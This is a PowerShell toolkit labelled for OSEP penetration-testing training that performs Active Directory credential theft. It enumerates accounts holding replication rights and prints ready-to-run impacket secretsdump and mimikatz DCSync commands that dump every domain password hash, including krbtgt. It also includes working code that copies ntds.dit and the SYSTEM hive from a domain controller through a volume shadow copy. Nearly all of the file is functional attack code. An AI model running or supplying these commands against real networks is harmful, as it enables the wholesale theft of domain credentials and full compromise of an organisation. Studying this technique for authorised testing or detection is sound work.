<#
╔══════════════════════════════════════════════════════════════════════════════╗
║          DCSYNC TOOLKIT — PowerShell + Kali — OSEP                           ║
╠══════════════════════════════════════════════════════════════════════════════╣
║                                                                              ║
║  WHAT IS DCSYNC?                                                             ║
║  DCSync mimics a Domain Controller's replication behavior.                   ║
║  It uses the MS-DRSR (Directory Replication Service Remote) protocol         ║
║  to ask a real DC: "Hey, I'm another DC, give me all the password hashes."  ║
║                                                                              ║
║  The DC responds with all user hashes because replication between DCs        ║
║  is a normal and expected operation.                                         ║
║                                                                              ║
║  PREREQUISITES (you need ONE of these):                                      ║
║  - Domain Admin account                                                      ║
║  - Account with these AD rights (on the domain object):                     ║
║      • DS-Replication-Get-Changes                                            ║
║      • DS-Replication-Get-Changes-All                                        ║
║      • DS-Replication-Get-Changes-In-Filtered-Set                           ║
║  - Enterprise Admins group membership                                        ║
║  - DC computer account                                                       ║
║                                                                              ║
║  PURE POWERSHELL LIMITATION:                                                 ║
║  DCSync requires implementing the MS-DRSR RPC protocol. This is extremely   ║
║  complex in pure PowerShell (thousands of lines of code). In practice,       ║
║  everyone uses mimikatz or impacket's secretsdump.py.                       ║
║                                                                              ║
║  THIS FILE PROVIDES:                                                         ║
║  1. AD recon to find DCSync-capable accounts                                ║
║  2. Impacket commands for actual DCSync from Kali                            ║
║  3. Mimikatz commands (if available on target)                               ║
║  4. PowerShell NTDS.dit extraction (alternative to DCSync)                  ║
╚══════════════════════════════════════════════════════════════════════════════╝
#>

# ============================================================
# STEP 1: RECON — Find accounts with DCSync rights
# ============================================================
# Before we can DCSync, we need an account with replication permissions.
# These functions help find such accounts.

function Find-DCSyncAccounts {
    <#
    .SYNOPSIS
    Finds accounts that have DCSync (replication) permissions in AD.
    Run this from any domain-joined machine with a domain user.
    #>
    
    Write-Host ""
    Write-Host "╔══════════════════════════════════════╗" -ForegroundColor Cyan
    Write-Host "║   DCSync Recon — Find Capable Users   ║" -ForegroundColor Cyan
    Write-Host "╚══════════════════════════════════════╝" -ForegroundColor Cyan
    Write-Host ""
    
    try {
        # Get the domain object
        $domain = [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()
        $domainDN = "DC=" + ($domain.Name -replace '\.', ',DC=')
        
        Write-Host "[*] Domain: $($domain.Name)" -ForegroundColor Gray
        Write-Host "[*] Domain DN: $domainDN" -ForegroundColor Gray
        Write-Host ""
        
        # GUIDs for replication rights
        # DS-Replication-Get-Changes: 1131f6aa-9c07-11d1-f79f-00c04fc2dcd2
        # DS-Replication-Get-Changes-All: 1131f6ad-9c07-11d1-f79f-00c04fc2dcd2
        
        $searcher = New-Object DirectoryServices.DirectorySearcher
        $searcher.SearchRoot = New-Object DirectoryServices.DirectoryEntry("LDAP://$domainDN")
        $searcher.Filter = "(objectClass=domain)"
        $searcher.SearchScope = "Base"
        
        # Get the security descriptor
        $searcher.PropertiesToLoad.Add("ntSecurityDescriptor") | Out-Null
        $result = $searcher.FindOne()
        
        if ($result) {
            $sd = New-Object System.DirectoryServices.ActiveDirectorySecurity
            $sd.SetSecurityDescriptorBinaryForm($result.Properties["ntsecuritydescriptor"][0])
            
            $replGuid1 = [Guid]"1131f6aa-9c07-11d1-f79f-00c04fc2dcd2"  # Get-Changes
            $replGuid2 = [Guid]"1131f6ad-9c07-11d1-f79f-00c04fc2dcd2"  # Get-Changes-All
            
            Write-Host "[*] Accounts with replication rights:" -ForegroundColor Yellow
            Write-Host ""
            
            foreach ($ace in $sd.GetAccessRules($true, $true, [System.Security.Principal.NTAccount])) {
                if ($ace.ObjectType -eq $replGuid1 -or $ace.ObjectType -eq $replGuid2) {
                    $right = if ($ace.ObjectType -eq $replGuid1) { "Get-Changes" } else { "Get-Changes-All" }
                    Write-Host "  [+] $($ace.IdentityReference) → $right" -ForegroundColor Green
                }
            }
        }
    } catch {
        Write-Host "[-] Error: $_" -ForegroundColor Red
        Write-Host "[!] Falling back to group-based enumeration..." -ForegroundColor Yellow
        
        # Fallback: Check known groups
        Write-Host ""
        Write-Host "[*] Domain Admins (always have DCSync rights):" -ForegroundColor Yellow
        try {
            $daGroup = [ADSI]"LDAP://CN=Domain Admins,CN=Users,$domainDN"
            $daGroup.member | ForEach-Object {
                $name = ($_ -split ',')[0] -replace 'CN=', ''
                Write-Host "  [+] $name" -ForegroundColor Green
            }
        } catch { Write-Host "  [-] Could not enumerate" -ForegroundColor Red }
        
        Write-Host ""
        Write-Host "[*] Enterprise Admins:" -ForegroundColor Yellow
        try {
            $eaGroup = [ADSI]"LDAP://CN=Enterprise Admins,CN=Users,$domainDN"
            $eaGroup.member | ForEach-Object {
                $name = ($_ -split ',')[0] -replace 'CN=', ''
                Write-Host "  [+] $name" -ForegroundColor Green
            }
        } catch { Write-Host "  [-] Could not enumerate (may not exist)" -ForegroundColor Red }
    }
}

# ============================================================
# STEP 2: DCSYNC VIA IMPACKET (From Kali)
# ============================================================
# This is the most practical method for OSEP.
# secretsdump.py implements the full MS-DRSR protocol.

function Show-DCSyncCommands {
    param(
        [String]$DC = "dc01.corp.local",
        [String]$DCIP = "10.10.10.1",
        [String]$Domain = "CORP",
        [String]$User = "administrator",
        [String]$Password = "P@ssword",
        [String]$Hash = "aad3b435b51404eeaad3b435b51404ee:5fbc3d5fec8206a30f4b6c473d68ae76"
    )
    
    Write-Host ""
    Write-Host "╔══════════════════════════════════════════════════════════╗" -ForegroundColor Cyan
    Write-Host "║  DCSYNC COMMANDS (Run from Kali)                         ║" -ForegroundColor Cyan
    Write-Host "╚══════════════════════════════════════════════════════════╝" -ForegroundColor Cyan
    Write-Host ""
    
    Write-Host "# ── secretsdump.py with password ──" -ForegroundColor Yellow
    Write-Host "impacket-secretsdump $Domain/${User}:'${Password}'@${DCIP}" -ForegroundColor White
    Write-Host ""
    
    Write-Host "# ── secretsdump.py with NTLM hash (PTH) ──" -ForegroundColor Yellow
    Write-Host "impacket-secretsdump -hashes $Hash $Domain/${User}@${DCIP}" -ForegroundColor White
    Write-Host ""
    
    Write-Host "# ── Dump specific user only (faster, stealthier) ──" -ForegroundColor Yellow
    Write-Host "impacket-secretsdump -just-dc-user krbtgt $Domain/${User}:'${Password}'@${DCIP}" -ForegroundColor White
    Write-Host "impacket-secretsdump -just-dc-user administrator $Domain/${User}:'${Password}'@${DCIP}" -ForegroundColor White
    Write-Host ""
    
    Write-Host "# ── DCSync with Kerberos ticket ──" -ForegroundColor Yellow
    Write-Host "export KRB5CCNAME=admin.ccache" -ForegroundColor White
    Write-Host "impacket-secretsdump -k -no-pass $Domain/${User}@${DC}" -ForegroundColor White
    Write-Host ""
    
    Write-Host "# ── Mimikatz (if running on target Windows) ──" -ForegroundColor Yellow
    Write-Host 'lsadump::dcsync /domain:corp.local /user:administrator' -ForegroundColor White
    Write-Host 'lsadump::dcsync /domain:corp.local /user:krbtgt' -ForegroundColor White
    Write-Host ""
}

# ============================================================
# STEP 3: NTDS.DIT EXTRACTION (Alternative to DCSync)
# ============================================================
# If we have access to the DC itself (e.g., via PSExec or WinRM),
# we can extract NTDS.dit directly. This file IS the AD database
# and contains all domain password hashes.

function Invoke-NTDSExtract {
    <#
    .SYNOPSIS
    Extracts NTDS.dit from a Domain Controller using Volume Shadow Copy.
    Must be run ON the DC with admin/SYSTEM privileges.
    #>
    param(
        [String]$OutputDir = "C:\Windows\Tasks"
    )
    
    Write-Host "[*] NTDS.dit Extraction via Volume Shadow Copy" -ForegroundColor Cyan
    Write-Host "[*] This must run ON the Domain Controller" -ForegroundColor Yellow
    
    # Verify we're on a DC
    $isDC = (Get-WmiObject Win32_ComputerSystem).DomainRole -ge 4
    if (-not $isDC) {
        Write-Host "[-] This machine is NOT a Domain Controller" -ForegroundColor Red
        Write-Host "[!] Use secretsdump.py from Kali instead (DCSync)" -ForegroundColor Yellow
        return
    }
    
    # Method: ntdsutil or vssadmin
    Write-Host "[*] Creating shadow copy of C:\ ..." -ForegroundColor Yellow
    
    # Use vssadmin to create a shadow copy
    $vssResult = vssadmin create shadow /for=C: 2>&1
    
    # Parse the shadow copy path from output
    $shadowPath = ($vssResult | Select-String "Shadow Copy Volume Name").ToString().Split(':')[1].Trim()
    
    if ($shadowPath) {
        Write-Host "[+] Shadow copy: $shadowPath" -ForegroundColor Green
        
        # Copy NTDS.dit from shadow
        Write-Host "[*] Copying NTDS.dit..." -ForegroundColor Yellow
        cmd /c "copy `"${shadowPath}\Windows\NTDS\ntds.dit`" `"$OutputDir\ntds.dit`"" 2>&1 | Out-Null
        
        # Also need SYSTEM hive for decryption
        Write-Host "[*] Copying SYSTEM hive..." -ForegroundColor Yellow
        cmd /c "copy `"${shadowPath}\Windows\System32\config\SYSTEM`" `"$OutputDir\system.hive`"" 2>&1 | Out-Null
        
        # Verify
        if ((Test-Path "$OutputDir\ntds.dit") -and (Test-Path "$OutputDir\system.hive")) {
            $ntdsSize = [math]::Round((Get-Item "$OutputDir\ntds.dit").Length / 1MB, 2)
            Write-Host "[+] NTDS.dit: $ntdsSize MB" -ForegroundColor Green
            Write-Host "[+] SYSTEM hive copied" -ForegroundColor Green
            
            Write-Host ""
            Write-Host "[*] Transfer to Kali and extract:" -ForegroundColor Yellow
            Write-Host "    impacket-secretsdump -ntds ntds.dit -system system.hive LOCAL" -ForegroundColor White
        }
        
        # Cleanup shadow copy
        vssadmin delete shadows /shadow=$shadowPath /quiet 2>&1 | Out-Null
    } else {
        Write-Host "[-] Shadow copy creation failed" -ForegroundColor Red
        Write-Host "[!] Alternative: Use ntdsutil" -ForegroundColor Yellow
        Write-Host '    ntdsutil "activate instance ntds" "ifm" "create full C:\Windows\Tasks\ifm" quit quit' -ForegroundColor White
    }
}

# ============================================================
# CHEAT SHEET
# ============================================================
Write-Host @"

╔══════════════════════════════════════════════════════════════╗
║          DCSync Toolkit — Loaded                             ║
╠══════════════════════════════════════════════════════════════╣
║                                                              ║
║  RECON:                                                      ║
║    Find-DCSyncAccounts    — Find users with DCSync rights    ║
║                                                              ║
║  ATTACK (from Kali):                                         ║
║    Show-DCSyncCommands    — Print impacket DCSync commands   ║
║                                                              ║
║  ALTERNATIVE (on DC itself):                                 ║
║    Invoke-NTDSExtract     — Extract NTDS.dit via VSS         ║
║                                                              ║
║  Quick DCSync from Kali:                                     ║
║    impacket-secretsdump CORP/admin:'P@ss'@10.10.10.1        ║
╚══════════════════════════════════════════════════════════════╝

"@ -ForegroundColor Cyan
